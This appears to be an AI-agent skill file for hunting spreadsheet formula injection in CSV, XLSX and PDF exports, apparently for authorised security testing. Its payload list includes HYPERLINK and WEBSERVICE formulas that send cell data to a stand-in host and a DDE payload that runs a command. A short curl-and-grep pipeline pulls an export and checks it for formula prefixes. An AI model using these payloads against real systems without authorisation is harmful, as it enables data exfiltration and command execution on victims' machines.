---
name: hunt-csv-injection
part: test
description: "Hunt spreadsheet formula injection in CSV, XLSX and PDF exports. Tests =, +, -, @, tab and CR prefixes, HYPERLINK and DDE payloads, then proves execution or data exfiltration in the exported file. 中文触发词：CSV注入、公式注入、表格导出、Excel"
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-csv-injection: formula injection

## MISSION
Find an export that writes user-controlled text into a spreadsheet cell without escaping formula prefixes. Prove that opening the file evaluates a formula, leaks data, or executes an external request.

## IRON RULES
1. Find every export: CSV, XLSX, TSV, PDF table, invoice, report.
2. Put the payload in a field that reaches the cell, not only the filename.
3. Test `=`, `+`, `-`, `@`, tab, CR and leading spaces.
4. Use a benign arithmetic canary first (`=1+1`), then a data payload.
5. HYPERLINK and DDE payloads need a spreadsheet that evaluates them.
6. Screenshot the formula bar, not only the rendered cell.
7. Raw CSV evidence and spreadsheet evidence are different artifacts.

## DEPTH CONTRACT
- **L1** export found → **L2** payload reaches cell → **L3** formula evaluates → **L4** data exfil or command → **L5** cross-user exposure.
- Exhaustion: every text field, every export format, every separator and quote mode.
- Re-entry: new export, new field, new format.

## PAYLOADS
```text
=1+1
=HYPERLINK("https://oob.example/?d="&A1,"click")
=cmd|' /C calc'!A0
@SUM(1+1)
+1+1
-1+1
=WEBSERVICE("https://oob.example/?d="&A1)
```

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; C="$O/csv"; mkdir -p "$C"
curl -sk -b "$C/jar" "https://$T/export.csv" -o "$C/export.csv"
grep -nE '(^|,)"?[=+@-]' "$C/export.csv" > "$C/formula-hits.txt" || true
head -20 "$C/formula-hits.txt"
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | value quoted with apostrophe | test quote mode, tab prefix, unicode |
| B | formula renders as text | check import mode, try XLSX |
| C | formula evaluated | capture formula bar and output |
| D | HYPERLINK blocked | try WEBSERVICE, DDE, external image |
| E | export requires role | test lower role and second tenant |

## OUTPUT
```
$O/csv/export.csv
$O/csv/formula-hits.txt
$O/csv/screenshot-formula.png
```

## HANDOFF
File download -> `hunt-file-upload`; PII -> `info-disclosure`; report -> `report-director`.

## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.
